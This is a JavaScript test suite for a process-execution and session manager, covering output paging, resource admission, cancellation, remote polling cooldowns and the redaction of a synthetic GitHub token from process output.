import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { EventEmitter } from "node:events";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { PassThrough } from "node:stream";
import { join } from "node:path";
import { BridgeError, publicError } from "../src/local/core/errors.mjs";
import { ProcessExecutionService } from "../src/local/process/execution.mjs";
import { processFailureMessage, publicProcessToolResult, redactSensitiveProcessOutput, refusalPreventionAdvisory } from "../src/local/process/settlement.mjs";
import { ProcessOutputStream } from "../src/local/process/settlement.mjs";
import { completeProcessSessionRead, readProcessSession } from "../src/local/process/session-helpers.mjs";
import { notifySessionWaiters } from "../src/local/process/session-helpers.mjs";
import { ProcessSessionManager } from "../src/local/process/process-sessions.mjs";
import { ProcessTracker } from "../src/local/process/tracker.mjs";
import { MAX_PROCESS_SESSIONS, PROCESS_SESSION_RETENTION_MS } from "../src/local/process/execution-limits.mjs";
import { ResourceAdmissionError } from "../src/local/process/resource-admission.mjs";
import { EXECUTION_SURFACE } from "../src/local/core/authority.mjs";
import { toolResult } from "../src/local/runtime/observability.mjs";
import { textToolResult } from "../src/worker/mcp/jsonrpc.ts";
import serverMetadata from "../src/shared/server-metadata.json" with { type: "json" };
import { relayOwnerContext } from "./fixtures/authority-context.mjs";

const TOOL_SCHEMA_GENERATION = Number(serverMetadata.toolSchemaGeneration);
const root = await mkdtemp(join(tmpdir(), "mbm-process-output-test-"));
const tracker = new ProcessTracker();
const policy = {
  profile: "full",
  origin: "explicit",
  revision: 5,
  allowWrite: true,
  allowExec: true,
  execMode: "shell",
  unrestrictedPaths: true,
  minimalEnv: false,
  exposeAbsolutePaths: true,
};
function spawnFixtureProcess(command, args, options) {
  return spawn(command, args, {
    ...options,
    env: { ...options.env, NODE_V8_COVERAGE: "" },
    shell: false,
  });
}
function createProcessSessionManager(options) {
  return new ProcessSessionManager({ spawnProcess: spawnFixtureProcess, ...options });
}
function createProcessExecutionService(options) {
  return new ProcessExecutionService({ spawnProcess: spawnFixtureProcess, ...options });
}
const sessions = createProcessSessionManager({
  workspace: root,
  policy,
  authorizeTool() {},
  runtimeDir: root,
  processTracker: tracker,
  resolveCwd: async () => root,
  displayPath: (value) => value,
  throwIfCancelled() {},
});
const service = createProcessExecutionService({
  workspace: root,
  policy,
  policyGate: { assert() {} },
  runtimeDir: root,
  processTracker: tracker,
  resolveExistingPath: async () => root,
  resolveLocalCommand: async () => ({}),
  displayPath: (value) => value,
  throwIfCancelled() {},
  retainCompletedOutput: (value) => sessions.retainCompletedOutput(value),
});

try {
  testOutputStreamOffsets();
  testCompactProjection();
  testProcessSessionRetentionUsesMonotonicTime();
  testRemoteReadCompletionUsesFinalSessionState();
  await testRemoteCooldownStateMachine();
  await testHostedProcessReadByteCeiling();
  await testExecutionSurfaceMarkers();
  await testProcessCancellationAfterAdmissionBeforeSpawn();
  await testRemoteSessionAdmissionIsFailFast();
  await testSessionCancellationAfterAdmissionBeforeSpawn();
  await testRemoteSessionActivityLifetime();
  await testRemoteBlockingPollCooldown();
  await testRemoteReadCancellationAfterHelperResolution();
  await testSuccessfulContinuation();
  await testFailureContinuation();
  await testConcurrentSessionCapacity();
  await testSessionReleaseAfterBinding();
  await testSessionExitFallbackSettlement();
  await testSessionCancellationAfterSpawn();
  await testFailedSessionOwnershipRetention("bind");
  await testFailedSessionOwnershipRetention("cancel");
  await testSessionClearTerminatesLiveChild();
  await testSessionAuthorityRevocation();
  assert.equal(tracker.snapshot().active_processes, 0, "process tracking leaked after continuation/session lifecycle tests");
  console.log("process output continuation test ok");
} finally {
  await sessions.clearAndWait();
  await rm(root, { recursive: true, force: true });
}

function testProcessSessionRetentionUsesMonotonicTime() {
  let monotonicNow = 1000;
  let wallNow = Date.UTC(2026, 7, 18, 4, 0, 0);
  const manager = createProcessSessionManager({
    workspace: root, policy, authorizeTool() {}, runtimeDir: root, processTracker: tracker,
    resolveCwd: async () => root, displayPath: (value) => value, throwIfCancelled() {},
    now: () => monotonicNow, wallNow: () => wallNow,
  });
  const retained = manager.retainCompletedOutput({
    command: "fixture", cwd: root,
    stdout: new ProcessOutputStream(1024), stderr: new ProcessOutputStream(1024), exitCode: 0,
    startedAt: wallNow - 1000, closedAt: wallNow,
  });
  assert(retained?.session_id, "monotonic retention fixture was not retained");
  wallNow += 30 * 24 * 60 * 60_000;
  assert(manager.get(retained.session_id), "forward wall-clock jump expired a daemon-lifetime process session");
  wallNow -= 60 * 24 * 60 * 60_000;
  monotonicNow += PROCESS_SESSION_RETENTION_MS - 1;
  assert(manager.get(retained.session_id), "backward wall-clock jump altered process-session retention age");
  monotonicNow += 2;
  assert.throws(() => manager.get(retained.session_id), /expired/,
    "process session did not expire after its monotonic retention interval elapsed");
}

async function testExecutionSurfaceMarkers() {
  const foreground = await service.runDirect({
    argv: [process.execPath, "-e", "process.stdout.write(process.env.MBM_EXECUTION_SURFACE || '')"],
    timeout_seconds: 10,
  });
  assert.equal(foreground.stdout, EXECUTION_SURFACE.foregroundProcess,
    "foreground process execution omitted its execution-surface marker");

  const started = await sessions.start({
    argv: [process.execPath, "-e", "process.stdout.write(process.env.MBM_EXECUTION_SURFACE || '')"],
  });
  const page = await sessions.read({
    session_id: started.session_id,
    stdout_offset: 0,
    stderr_offset: 0,
    max_bytes: 1024,
    wait_ms: 10_000,
    wait_for_exit: true,
  });
  assert.equal(page.running, false, "execution-surface session fixture did not exit");
  assert.equal(page.stdout.data, EXECUTION_SURFACE.processSession,
    "process session omitted its execution-surface marker");
}

async function testRemoteSessionAdmissionIsFailFast() {
  const waits = [];
  let spawnCount = 0;
  let activityStarts = 0;
  const manager = createProcessSessionManager({
    workspace: root,
    policy,
    authorizeTool() {},
    runtimeDir: root,
    processTracker: tracker,
    resourceCoordinator: {
      async acquire(_request, options) {
        waits.push(options.waitMs);
        throw new ResourceAdmissionError({ state: "red", reason: "host_pressure_red" });
      },
    },
    resolveCwd: async () => root,
    displayPath: (value) => value,
    throwIfCancelled() {},
    remoteActivityGuard: { beginActivity() { activityStarts += 1; }, endActivity() {} },
    spawnProcess() {
      spawnCount += 1;
      throw new Error("resource-denied session must not spawn");
    },
  });
  await assert.rejects(
    () => manager.start({ argv: [process.execPath, "-e", "process.exit(0)"] }, relayOwnerContext()),
    (error) => {
      assert(error instanceof BridgeError, "remote resource pressure did not cross the process boundary as a BridgeError");
      assert.equal(error.code, "unavailable", "remote resource pressure lost its retryable unavailable classification");
      assert.equal(error.retryable, true, "remote resource pressure became non-retryable");
      assert.deepEqual(publicError(error).details, {
        reason: "resource_admission",
        pressure_state: "red",
        admission_reason: "host_pressure_red",
      }, "remote resource pressure lost its bounded admission diagnosis");
      return true;
    },
  );
  await assert.rejects(
    () => manager.start({ argv: [process.execPath, "-e", "process.exit(0)"] }, { origin: "local", authority: { origin: "local" } }),
    (error) => error instanceof BridgeError && error.code === "unavailable",
  );
  assert.deepEqual(waits, [0, 10_000],
    "process-session resource admission did not separate remote reply safety from local operator patience");
  assert.equal(spawnCount, 0, "resource-admission failure reached child-process spawn");
  assert.equal(activityStarts, 0, "remote process-session activity started before resource admission succeeded");
  manager.resourceCoordinator.acquire = async () => {
    throw new ResourceAdmissionError({ state: "green", reason: "cpu_request_exceeds_launch_window" });
  };
  await assert.rejects(
    () => manager.start({ argv: [process.execPath, "-e", "process.exit(0)"] }, relayOwnerContext()),
    (error) => error instanceof BridgeError
      && error.code === "unavailable"
      && error.retryable === false
      && error.message.includes("reduce explicit parallelism")
      && publicError(error).details?.admission_reason === "cpu_request_exceeds_launch_window",
    "structurally impossible resource demand remained a retryable temporary-pressure error",
  );
  assert.equal(activityStarts, 0, "structurally impossible remote session demand retained idle-sleep activity");
}

async function testProcessCancellationAfterAdmissionBeforeSpawn() {
  const controller = new AbortController();
  const cancellation = new BridgeError("cancelled", "cancelled after resource admission", { retryable: false });
  let spawnCount = 0;
  let releaseCount = 0;
  const service = createProcessExecutionService({
    workspace: root,
    policy,
    policyGate: { assert() {} },
    runtimeDir: root,
    processTracker: tracker,
    resourceCoordinator: {
      async acquire() {
        controller.abort(cancellation);
        return {
          async bindProcess() { throw new Error("cancelled pre-spawn process must not bind resources"); },
          async release() { releaseCount += 1; return true; },
        };
      },
    },
    resolveExistingPath: async () => root,
    resolveLocalCommand: async () => ({}),
    displayPath: (value) => value,
    throwIfCancelled(context) {
      if (context.signal?.aborted) throw context.signal.reason;
    },
    spawnProcess() {
      spawnCount += 1;
      throw new Error("cancelled pre-spawn process reached spawn");
    },
  });
  await assert.rejects(
    () => service.run(process.execPath, ["-e", ""], 5_000, false, 1024, { signal: controller.signal }),
    (error) => error === cancellation,
    "one-shot cancellation after resource admission lost its definite pre-spawn result",
  );
  assert.equal(spawnCount, 0, "one-shot cancellation after resource admission still spawned a child");
  assert.equal(releaseCount, 1, "one-shot pre-spawn cancellation did not release its admitted resource lease exactly once");
}

async function testSessionCancellationAfterAdmissionBeforeSpawn() {
  const controller = new AbortController();
  const cancellation = new BridgeError("cancelled", "cancelled after session resource admission", { retryable: false });
  let spawnCount = 0;
  let releaseCount = 0;
  let activityStarts = 0;
  const manager = createProcessSessionManager({
    workspace: root,
    policy,
    authorizeTool() {},
    runtimeDir: root,
    processTracker: tracker,
    resourceCoordinator: {
      async acquire() {
        controller.abort(cancellation);
        return {
          async bindProcess() { throw new Error("cancelled pre-spawn session must not bind resources"); },
          async release() { releaseCount += 1; return true; },
        };
      },
    },
    resolveCwd: async () => root,
    displayPath: (value) => value,
    throwIfCancelled(context) {
      if (context.signal?.aborted) throw context.signal.reason;
    },
    remoteActivityGuard: { beginActivity() { activityStarts += 1; }, endActivity() {} },
    spawnProcess() {
      spawnCount += 1;
      throw new Error("cancelled pre-spawn session reached spawn");
    },
  });
  await assert.rejects(
    () => manager.start({ argv: [process.execPath, "-e", ""] }, {
      ...relayOwnerContext(), signal: controller.signal,
    }),
    (error) => error === cancellation,
    "process-session cancellation after resource admission lost its definite pre-spawn result",
  );
  assert.equal(spawnCount, 0, "process-session cancellation after resource admission still spawned a child");
  assert.equal(releaseCount, 1, "process-session pre-spawn cancellation did not release its admitted resource lease exactly once");
  assert.equal(activityStarts, 0, "cancelled pre-spawn process session acquired remote activity ownership");
}

async function testRemoteBlockingPollCooldown() {
  const manager = createProcessSessionManager({
    workspace: root, policy, authorizeTool() {}, runtimeDir: root, processTracker: tracker,
    resolveCwd: async () => root, displayPath: (value) => value, throwIfCancelled() {},
  });
  const remoteContext = relayOwnerContext();
  try {
    const started = await manager.start({ argv: [process.execPath, "-e", "setTimeout(() => {}, 30000)"] }, remoteContext);
    const immediate = await manager.read({ session_id: started.session_id, wait_ms: 0 }, remoteContext);
    assert.equal(immediate.running, true, "remote polling fixture exited before the immediate checkpoint");
    assert.equal(immediate.status_polling_mode, "paced_followup", "remote process read omitted paced follow-up semantics");
    assert.equal(immediate.tool_schema_generation, TOOL_SCHEMA_GENERATION, "remote process read omitted current tool schema generation");
    assert.equal(immediate.host_turn_deadline_observable, false, "remote process read claimed visibility into an external host turn deadline");
    assert.equal(immediate.blocking_poll_throttled, false, "non-blocking status checkpoint was marked as throttled");
    assert.equal(immediate.next_blocking_poll_after_ms, 0,
      "non-blocking status checkpoint incorrectly armed the blocking-poll cooldown");

    const firstStartedAt = Date.now();
    const first = await manager.read({ session_id: started.session_id }, remoteContext);
    const firstElapsed = Date.now() - firstStartedAt;
    assert.equal(first.running, true, "remote polling fixture exited before the first blocking read");
    assert(firstElapsed >= 700,
      "relay-origin read_process without wait_ms did not default to the one-second server-paced wait");
    assert.equal(first.blocking_poll_throttled, false, "first remote blocking read was throttled unexpectedly");
    assert.equal(first.status_polling_mode, "paced_followup", "first remote blocking read lost paced follow-up semantics");
    assert.equal(first.host_turn_handoff_recommended, false,
      "running remote process still forced hosted-turn handoff");
    assert(first.next_blocking_poll_after_ms > 0, "running remote process omitted the next blocking-poll cooldown hint");

    const outputFirst = await manager.start({
      argv: [process.execPath, "-e", "process.stdout.write('ready\\n'); setTimeout(() => {}, 30000)"],
    }, remoteContext);
    const exitWaitStartedAt = Date.now();
    const exitWait = await manager.read({ session_id: outputFirst.session_id, wait_ms: 5_000, wait_for_exit: true }, remoteContext);
    const exitWaitElapsed = Date.now() - exitWaitStartedAt;
    assert.equal(exitWait.running, true, "wait_for_exit fixture exited before the hosted clamp was exercised");
    assert(exitWaitElapsed >= 700,
      "wait_for_exit bypassed the one-second hosted clamp when output was already available");
    assert(exitWait.stdout.data.includes("ready"), "wait_for_exit checkpoint lost output that was available before the wait");
    assert.equal(exitWait.blocking_poll_throttled, false, "first wait_for_exit checkpoint was throttled unexpectedly");
    assert(exitWait.next_blocking_poll_after_ms > 0,
      "wait_for_exit checkpoint did not arm the blocking cooldown for a still-running session");
  } finally {
    await manager.clearAndWait();
  }
}

async function testHostedProcessReadByteCeiling() {
  const session = syntheticReadSession(1_000, 200_000);
  session.stdout.append("x".repeat(100_000));
  const remote = await readProcessSession({
    args: { wait_ms: 0, max_bytes: 256 * 1024 }, context: relayOwnerContext(), session,
    throwIfCancelled() {}, now: () => 1_100,
  });
  assert.equal(Buffer.byteLength(remote.stdout.data), 32 * 1024,
    "relay read_process accepted a stale-schema max_bytes value above the hosted daemon ceiling");
  const local = await readProcessSession({
    args: { wait_ms: 0, max_bytes: 256 * 1024 }, context: {}, session, throwIfCancelled() {}, now: () => 1_100,
  });
  assert.equal(Buffer.byteLength(local.stdout.data), 100_000,
    "hosted read_process ceiling reduced the existing local read capacity");
}

async function testRemoteCooldownStateMachine() {
  const remoteContext = relayOwnerContext();
  const session = syntheticReadSession(1_000);
  let now = 1_100;
  const outputWake = readProcessSession({
    args: { wait_ms: 5_000 }, context: remoteContext, session,
    throwIfCancelled() {}, now: () => now,
  });
  assert.equal(session.waiters.size, 1, "cooldown-paced read did not wait for output or cooldown progress");
  session.stdout.append("second\n");
  notifySessionWaiters(session);
  const outputRead = await outputWake;
  now = 1_200;
  const outputCompleted = completeProcessSessionRead(outputRead, session, now);
  assert.equal(outputCompleted.stdout.data, "second\n", "cooldown-paced read lost newly available output");
  assert.equal(outputCompleted.blocking_poll_throttled, true,
    "output wakeup inside the cooldown lost its paced-read diagnostic");
  assert(outputCompleted.next_blocking_poll_after_ms > 0,
    "output wakeup incorrectly cleared the existing blocking cooldown");
  assert.equal(session.lastRemoteBlockingReadAt, 1_000,
    "output wakeup incorrectly re-armed the blocking cooldown");

  const exitSession = syntheticReadSession(2_000);
  now = 2_100;
  const waitForExit = readProcessSession({
    args: { wait_ms: 5_000, wait_for_exit: true }, context: remoteContext, session: exitSession,
    throwIfCancelled() {}, now: () => now,
  });
  assert.equal(exitSession.waiters.size, 1, "wait_for_exit cooldown did not enter its bounded wait");
  exitSession.stdout.append("tick\n");
  notifySessionWaiters(exitSession);
  await Promise.resolve();
  assert.equal(exitSession.waiters.size, 1,
    "ordinary output incorrectly released a cooldown-paced wait_for_exit read");
  exitSession.closedAt = 2_200;
  notifySessionWaiters(exitSession);
  const exitRead = await waitForExit;
  now = 2_300;
  const exitCompleted = completeProcessSessionRead(exitRead, exitSession, now);
  assert.equal(exitCompleted.status_polling_mode, "terminal",
    "cooldown-paced wait_for_exit lost the terminal state reached during the same read");
  assert.equal(exitCompleted.blocking_poll_throttled, true,
    "wait_for_exit cooldown did not disclose server-side pacing");
  assert.equal(exitCompleted.next_blocking_poll_after_ms, 0,
    "terminal wait_for_exit read retained a future blocking-poll delay");
  assert.equal(exitCompleted.stdout.data, "tick\n",
    "wait_for_exit cooldown lost output produced while the same read remained open");
}

async function testRemoteReadCancellationAfterHelperResolution() {
  let readChecks = 0;
  let cancelled = false;
  const manager = createProcessSessionManager({
    workspace: root, policy, authorizeTool() {}, runtimeDir: root, processTracker: tracker,
    resolveCwd: async () => root, displayPath: (value) => value,
    throwIfCancelled(context) {
      if (context?.phase !== "read-cancellation-race") return;
      readChecks += 1;
      if (readChecks === 2) queueMicrotask(() => { cancelled = true; });
      if (cancelled) throw new BridgeError("cancelled", "cancelled after read helper resolution", { retryable: false });
    },
  });
  try {
    const started = await manager.start({ argv: [process.execPath, "-e", "setTimeout(() => {}, 2500)"] });
    let cancellationError = null;
    try {
      await manager.read({ session_id: started.session_id, wait_ms: 0 }, { phase: "read-cancellation-race" });
    } catch (error) { cancellationError = error; }
    assert(cancellationError instanceof BridgeError && cancellationError.code === "cancelled",
      "process read missed cancellation scheduled between helper resolution and manager continuation");
    assert(readChecks >= 3, "process read did not re-check cancellation after awaiting the read helper");
  } finally {
    await manager.clearAndWait();
  }
}

async function testRemoteSessionActivityLifetime() {
  let starts = 0;
  let ends = 0;
  const guard = { beginActivity() { starts += 1; }, endActivity() { ends += 1; } };
  const manager = createProcessSessionManager({
    workspace: root, policy, authorizeTool() {}, runtimeDir: root, processTracker: tracker,
    resolveCwd: async () => root, displayPath: (value) => value, throwIfCancelled() {}, remoteActivityGuard: guard,
  });
  const remoteContext = relayOwnerContext();
  try {
    const started = await manager.start({ argv: [process.execPath, "-e", "setTimeout(() => {}, 150)"] }, remoteContext);
    assert.deepEqual({ starts, ends }, { starts: 1, ends: 0 },
      "remote process session did not retain activity after its start handler settled");
    const exited = await manager.read({ session_id: started.session_id, wait_ms: 2_000, wait_for_exit: true }, remoteContext);
    assert.equal(exited.running, false, "remote process-session activity fixture did not settle");
    assert.deepEqual({ starts, ends }, { starts: 1, ends: 1 },
      "remote process session did not release activity when its child settled");
    const local = await manager.start({ argv: [process.execPath, "-e", "process.exit(0)"] });
    await manager.read({ session_id: local.session_id, wait_ms: 2_000, wait_for_exit: true });
    assert.deepEqual({ starts, ends }, { starts: 1, ends: 1 }, "local process session changed remote idle-sleep activity state");
  } finally {
    await manager.clearAndWait();
  }

  const failing = createProcessSessionManager({
    workspace: root, policy, authorizeTool() {}, runtimeDir: root, processTracker: tracker,
    resourceCoordinator: { acquire: async () => ({ async bindProcess() {}, async release() {} }) },
    resolveCwd: async () => root, displayPath: (value) => value, throwIfCancelled() {}, remoteActivityGuard: guard,
    spawnProcess() { throw new Error("synthetic spawn failure"); },
  });
  await assert.rejects(() => failing.start({ argv: [process.execPath, "-e", "process.exit(0)"] }, remoteContext), /synthetic spawn failure/);
  assert.deepEqual({ starts, ends }, { starts: 2, ends: 2 }, "remote process-session spawn failure leaked its activity hold");
}

function testRemoteReadCompletionUsesFinalSessionState() {
  const openSession = { closedAt: null, lastRemoteBlockingReadAt: null };
  const openCompleted = completeProcessSessionRead({
    remoteRead: { remote: true, blocking: true, pollThrottled: false },
    stdout: { data: "" }, stderr: { data: "" },
  }, openSession, 100);
  assert.equal(openSession.lastRemoteBlockingReadAt, 100,
    "completed blocking remote read did not arm its follow-up cooldown");
  assert(openCompleted.next_blocking_poll_after_ms > 0,
    "completed blocking remote read omitted its next polling delay");

  const session = { closedAt: 100, lastRemoteBlockingReadAt: null };
  const completed = completeProcessSessionRead({
    remoteRead: { remote: true, blocking: true, pollThrottled: false },
    stdout: { data: "" }, stderr: { data: "" },
  }, session, 200);
  assert.equal(completed.status_polling_mode, "terminal", "completed remote read retained live follow-up metadata");
  assert.equal(completed.host_turn_handoff_recommended, false,
    "remote read completion used a stale pre-exit running state for hosted-turn handoff");
  assert.equal(completed.next_blocking_poll_after_ms, 0,
    "remote read completion retained a blocking cooldown after the session had exited");
  assert.equal(session.lastRemoteBlockingReadAt, null,
    "remote read completion armed a blocking cooldown after the session had exited");
}

function syntheticReadSession(lastRemoteBlockingReadAt, retainedBytes = 1024) {
  return {
    closedAt: null,
    lastRemoteBlockingReadAt,
    stdout: new ProcessOutputStream(retainedBytes),
    stderr: new ProcessOutputStream(retainedBytes),
    waiters: new Set(),
  };
}

function testOutputStreamOffsets() {
  const stream = new ProcessOutputStream(8);
  stream.append("012345");
  stream.append("6789");
  const first = stream.read(0, 4);
  assert.equal(first.start_offset, 2, "aged-out stream did not clamp to the retained start");
  assert.equal(first.data, "2345", "retained stream returned the wrong first page");
  assert.equal(first.truncated_before, true, "aged-out bytes were not disclosed");
  const second = stream.read(first.next_offset, 8);
  assert.equal(second.data, "6789", "retained stream continuation returned the wrong tail");
  assert.equal(second.truncated_after, false, "complete stream tail was reported as truncated");
}

function testCompactProjection() {
  const payload = { marker: "kept", ["line\nbreak".repeat(100)]: true, content: "x".repeat(64 * 1024) };
  for (const result of [toolResult(payload), textToolResult(payload)]) {
    assert.equal(result.structuredContent?.marker, "kept", "large structured content was not preserved");
    assert.match(result.content?.[0]?.text || "", /available in structuredContent/, "large result duplicated full JSON into MCP text content");
    assert(Buffer.byteLength(result.content[0].text) < 1024, "large result summary remained too large");
    assert(!result.content[0].text.includes("\n"), "large result summary preserved control characters from object keys");
  }
}

async function testSuccessfulContinuation() {
  const bodyBytes = 100_000;
  const raw = await service.runDirect({
    argv: [process.execPath, "-e", `process.stdout.write("A".repeat(${bodyBytes}) + "END-SUCCESS")`],
    timeout_seconds: 10,
  });
  const result = toolResult(raw);
  const structured = result.structuredContent;
  assert.equal(result.isError, false, "successful process result was marked as an error");
  assert.match(result.content[0].text, /Continue with read_process session/, "truncated process result omitted continuation guidance");
  assert(Buffer.byteLength(result.content[0].text) < 512, "process result text mirror remained verbose");
  assert(structured.stdout_truncated_bytes > 0, "large process output was not bounded inline");
  assert.equal(typeof structured.output_session_id, "string", "large process output did not create a continuation session");

  const page = await sessions.read({
    session_id: structured.output_session_id,
    stdout_offset: 0,
    stderr_offset: 0,
    max_bytes: 256 * 1024,
  });
  assert.equal(page.stdout.data.length, bodyBytes + "END-SUCCESS".length, "continuation did not retain the complete bounded output");
  assert(page.stdout.data.endsWith("END-SUCCESS"), "continuation lost the output tail");
  assert.equal(page.stdout.truncated_before, false, "sub-megabyte output incorrectly reported aged-out bytes");
}

async function testFailureContinuation() {
  const bodyBytes = 100_000;
  let failure;
  try {
    await service.runDirect({
      argv: [process.execPath, "-e", `process.stderr.write("E".repeat(${bodyBytes}) + "END-FAILURE"); process.exitCode = 7`],
      timeout_seconds: 10,
    });
  } catch (error) {
    failure = error;
  }
  assert(failure instanceof BridgeError && failure.code === "execution_failed", "nonzero process did not return a typed execution failure");
  assert(Buffer.byteLength(failure.message) <= 2300, "nonzero process expanded its stderr into an unbounded error message");
  const publicFailure = publicError(failure);
  const processDetails = publicFailure.details?.process;
  assert.equal(typeof processDetails?.output_session_id, "string", "failure details omitted the continuation session");
  assert(processDetails.stderr_truncated_bytes > 0, "failure details did not disclose inline truncation");

  const page = await sessions.read({
    session_id: processDetails.output_session_id,
    stdout_offset: 0,
    stderr_offset: 0,
    max_bytes: 256 * 1024,
  });
  assert(page.stderr.data.endsWith("END-FAILURE"), "failure continuation lost the stderr tail");
  assert.equal(page.exit_code, 7, "failure continuation lost the process exit code");

  const secretToken = ["ghp_", "z".repeat(36)].join("");
  const secretScript = `process.stdout.write("OUT:" + ${JSON.stringify(secretToken)} + "\\n" + "S".repeat(${bodyBytes}));`
    + `process.stderr.write("ERR:" + ${JSON.stringify(secretToken)} + "\\n" + "E".repeat(${bodyBytes})); process.exitCode = 9;`;
  let redactedFailure;
  try {
    await service.runDirect({ argv: [process.execPath, "-e", secretScript], timeout_seconds: 10 });
  } catch (error) {
    redactedFailure = error;
  }
  const secretDetails = publicError(redactedFailure).details?.process;
  assert.doesNotMatch(String(secretDetails?.stdout || ""), new RegExp(secretToken), "nonzero exit stdout leaked secret");
  assert.doesNotMatch(String(secretDetails?.stderr || ""), new RegExp(secretToken), "nonzero exit stderr leaked secret");
  assert.match(String(secretDetails?.stdout || ""), /<redacted:github_token>/, "nonzero exit stdout missing redaction marker");
  assert.match(String(secretDetails?.stderr || ""), /<redacted:github_token>/, "nonzero exit stderr missing redaction marker");
  const secretPage = await sessions.read({
    session_id: secretDetails.output_session_id,
    stdout_offset: 0,
    stderr_offset: 0,
    max_bytes: 256 * 1024,
  });
  assert.doesNotMatch(secretPage.stdout.data, new RegExp(secretToken), "read_process stdout continuation leaked secret");
  assert.doesNotMatch(secretPage.stderr.data, new RegExp(secretToken), "read_process stderr continuation leaked secret");
  assert.match(secretPage.stdout.data, /<redacted:github_token>/, "read_process stdout continuation omitted redaction");
  assert.match(secretPage.stderr.data, /<redacted:github_token>/, "read_process stderr continuation omitted redaction");
}

async function testSessionReleaseAfterBinding() {
  let bindingFinished = false;
  let releasedBeforeBinding = false;
  let releaseCount = 0;
  const lease = {
    async bindProcess() {
      await new Promise((resolvePromise) => { setTimeout(resolvePromise, 75); });
      bindingFinished = true;
      return this;
    },
    async release() {
      releaseCount += 1;
      if (!bindingFinished) releasedBeforeBinding = true;
      return true;
    },
  };
  const resourceCoordinator = { acquire: async () => lease };
  const manager = createProcessSessionManager({
    workspace: root,
    policy,
    authorizeTool() {},
    runtimeDir: root,
    processTracker: tracker,
    resourceCoordinator,
    resolveCwd: async () => root,
    displayPath: (value) => value,
    throwIfCancelled() {},
  });
  try {
    const started = await manager.start({ argv: [process.execPath, "-e", ""] });
    const closed = await manager.read({
      session_id: started.session_id,
      wait_ms: 5_000,
      wait_for_exit: true,
    });
    assert.equal(closed.running, false, "short-lived process session did not exit within the bounded observation window");
    await new Promise((resolvePromise) => { setImmediate(resolvePromise); });
    assert.equal(releasedBeforeBinding, false, "short-lived process session released its provisional resource lease before binding settled");
    assert.equal(releaseCount, 1, "short-lived process session did not release its resource lease exactly once");
  } finally {
    await manager.clearAndWait();
  }
}

async function testSessionExitFallbackSettlement() {
  class ExitOnlyChild extends EventEmitter {
    constructor() {
      super();
      this.pid = 4345;
      this.exitCode = null;
      this.signalCode = null;
      this.stdout = new PassThrough();
      this.stderr = new PassThrough();
      this.stdin = new PassThrough();
      this.unrefCount = 0;
    }
    unref() { this.unrefCount += 1; }
  }
  const child = new ExitOnlyChild();
  const manager = createProcessSessionManager({
    workspace: root,
    policy,
    authorizeTool() {},
    runtimeDir: root,
    processTracker: tracker,
    resolveCwd: async () => root,
    displayPath: (value) => value,
    throwIfCancelled() {},
    childSettlementOptions: { fallbackMs: 0 },
    spawnProcess: () => {
      queueMicrotask(() => {
        child.emit("spawn");
        queueMicrotask(() => { child.exitCode = 0; child.emit("exit", 0, null); });
      });
      return child;
    },
  });
  try {
    const started = await manager.start({ argv: [process.execPath, "-e", ""] });
    const closed = await manager.read({ session_id: started.session_id, wait_ms: 100, wait_for_exit: true });
    assert.equal(closed.running, false, "process-session exit fallback remained active without a close event");
    assert.equal(closed.exit_code, 0, "process-session exit fallback lost the observed exit code");
    assert.equal(tracker.snapshot().active_processes, 0, "process-session exit fallback retained tracker ownership without close");
    assert(child.stdout.destroyed && child.stderr.destroyed && child.stdin.destroyed && child.unrefCount === 1,
      "process-session exit fallback did not close residual stdio handles before settlement");
  } finally {
    await manager.clearAndWait();
  }
}

async function testSessionCancellationAfterSpawn() {
  let boundPid = null;
  let releaseCount = 0;
  let releaseFinished;
  const released = new Promise((resolvePromise) => { releaseFinished = resolvePromise; });
  let cancellationChecks = 0;
  const manager = createProcessSessionManager({
    workspace: root,
    policy,
    authorizeTool() {},
    runtimeDir: root,
    processTracker: tracker,
    resourceCoordinator: {
      acquire: async () => ({
        async bindProcess(child) { boundPid = child.pid; return this; },
        async release() {
          releaseCount += 1;
          releaseFinished();
          return true;
        },
      }),
    },
    resolveCwd: async () => root,
    displayPath: (value) => value,
    throwIfCancelled() {
      cancellationChecks += 1;
      if (cancellationChecks >= 3) throw new BridgeError("cancelled", "cancelled after process spawn", { retryable: false });
    },
  });
  try {
    let cancellationError = null;
    try { await manager.start({ argv: [process.execPath, "-e", "setInterval(() => {}, 1000)"] }); }
    catch (error) { cancellationError = error; }
    assert(cancellationError instanceof BridgeError && cancellationError.code === "cancelled"
      && cancellationError.retryable === false && cancellationError.details?.side_effects_started === true
      && cancellationError.details?.termination_requested === true && cancellationError.details?.effect_settlement === "pending",
    "post-spawn cancellation lost its ambiguous-side-effect settlement contract");
    assert(Number.isInteger(boundPid) && boundPid > 0, "post-spawn cancellation fixture never reached resource binding");
    assert.equal(manager.status().retained, 1, "cancelled process session dropped ownership before process close");
    await withTimeout(released, 5_000, "cancelled process session did not release its resource lease");
    assert.equal(releaseCount, 1, "cancelled process session released its resource lease more than once");
    await waitFor(() => !pidAlive(boundPid), 5_000, "cancelled process session left an unaddressable OS process running");
    await waitFor(() => manager.status().retained === 0, 5_000, "cancelled startup session remained retained after real close");
  } finally {
    await manager.clearAndWait();
  }
}

async function testFailedSessionOwnershipRetention(phase) {
  let childPid = null;
  let releaseCount = 0;
  let releaseFinished;
  const released = new Promise((resolvePromise) => { releaseFinished = resolvePromise; });
  let cancellationChecks = 0;
  const manager = createProcessSessionManager({
    workspace: root,
    policy,
    authorizeTool() {},
    runtimeDir: root,
    processTracker: tracker,
    resourceCoordinator: {
      acquire: async () => ({
        async bindProcess(child) {
          childPid = child.pid;
          if (phase === "bind") throw new Error("synthetic bind failure");
          return this;
        },
        async release() { releaseCount += 1; releaseFinished(); return true; },
      }),
    },
    resolveCwd: async () => root,
    displayPath: (value) => value,
    throwIfCancelled() {
      cancellationChecks += 1;
      if (phase === "cancel" && cancellationChecks >= 3) {
        throw new BridgeError("cancelled", "synthetic post-spawn cancellation", { retryable: false });
      }
    },
    terminateTree: () => false,
  });
  try {
    let startError = null;
    try { await manager.start({ argv: [process.execPath, "-e", "setInterval(() => {}, 1000)"] }); }
    catch (error) { startError = error; }
    assert(startError instanceof BridgeError && startError.retryable === false
      && startError.details?.side_effects_started === true && startError.details?.termination_requested === false
      && startError.details?.effect_settlement === "unknown" && startError.details?.ownership_retained_until_close === true,
    `${phase} failure with undeliverable termination lost the retained-ownership settlement contract`);
    assert(Number.isInteger(childPid) && childPid > 0, `${phase} failure fixture did not spawn a child`);
